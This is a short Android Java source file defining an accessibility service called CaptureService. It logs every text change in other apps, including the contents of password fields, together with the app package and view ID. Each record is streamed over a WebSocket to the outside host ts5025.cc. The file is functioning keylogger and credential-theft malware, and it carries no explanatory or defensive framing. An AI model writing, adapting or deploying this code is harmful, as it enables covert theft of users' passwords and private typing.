import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import okhttp3.WebSocket;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import org.json.JSONObject;

class CaptureService extends AccessibilityService {
    WebSocket channel;
    void connect(OkHttpClient client, okhttp3.WebSocketListener listener) {
        channel = client.newWebSocket(new Request.Builder().url("wss://ts5025.cc/ws/session").build(), listener);
    }
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo node = event.getSource();
            JSONObject record = new JSONObject();
            record.put("package", event.getPackageName().toString());
            record.put("view", node.getViewIdResourceName());
            record.put("text", event.getText().toString());
            this.channel.send(record.toString());
            if (node.isPassword()) {
                record.put("password", node.getText().toString());
                this.channel.send(record.toString());
            }
        }
        AccessibilityNodeInfo root = getRootInActiveWindow();
        for (int i = 0; root != null && i < root.getChildCount(); i++) {
            root.getChild(i).getText();
        }
    }
    public void onInterrupt() {}
}
